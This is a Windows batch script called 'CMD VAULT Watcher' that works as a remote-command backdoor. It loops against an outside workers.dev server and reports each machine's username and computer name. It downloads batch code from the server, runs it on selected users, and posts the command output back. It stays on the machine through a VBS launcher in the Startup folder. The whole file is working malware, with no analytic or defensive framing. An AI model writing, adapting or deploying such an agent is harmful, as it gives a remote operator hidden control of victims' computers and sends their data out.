@echo off
setlocal EnableExtensions
title CMD VAULT Watcher

set "URL=https://cmd-vault.alexainttuff.workers.dev"
set "INTERVAL=2"
set "RESTART_MINUTES=10"

rem ===== relaunch loop: closes itself and starts fresh every X minutes =====
set /a SECONDS_TOTAL=RESTART_MINUTES*60

:CHECK
curl -fLsS --max-time 20 -X POST --data "%USERNAME%|%COMPUTERNAME%" "%URL%/checkin" >nul 2>&1

curl -fLsS --max-time 20 -o "%TEMP%\cmdvault_new.bat" "%URL%/code"
if errorlevel 1 goto WAIT

rem -- empty /code = no command, just idle
for %%A in ("%TEMP%\cmdvault_new.bat") do if %%~zA equ 0 goto WAIT

rem -- run every time the command changes; delete marker after running
if exist "%TEMP%\cmdvault_last.txt" (
    fc /b "%TEMP%\cmdvault_new.bat" "%TEMP%\cmdvault_last.txt" >nul 2>&1
    if not errorlevel 1 goto WAIT
)

copy /y "%TEMP%\cmdvault_new.bat" "%TEMP%\cmdvault_last.txt" >nul 2>&1

rem -- targets check: run only if no selection or this user is selected
set "TARGETS="
for /f "usebackq delims=" %%T in (`curl -fLsS --max-time 20 "%URL%/targets"`) do set "TARGETS=%%T"

set "RUNIT="
if not defined TARGETS set "RUNIT=1"
if defined TARGETS for %%U in (%TARGETS%) do if /i "%%U"=="%USERNAME%" set "RUNIT=1"
if not defined RUNIT goto WAIT

rem -- run the command and send the output back
call "%TEMP%\cmdvault_new.bat" > "%TEMP%\cmdvault_out.txt" 2>&1
curl -fLsS --max-time 30 -X POST -H "X-User: %USERNAME%" --data-binary "@%TEMP%\cmdvault_out.txt" "%URL%/output" >nul 2>&1
del "%TEMP%\cmdvault_out.txt" >nul 2>&1

:WAIT
timeout /t %INTERVAL% /nobreak >nul

rem -- restart timer: exit and relaunch when the countdown hits zero
set /a SECONDS_TOTAL-=INTERVAL+1

if %SECONDS_TOTAL% leq 0 (
    del "%TEMP%\cmdvault_new.bat" "%TEMP%\cmdvault_last.txt" >nul 2>&1
    start "" "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\windowLocal.vbs"
    exit
)

goto CHECK
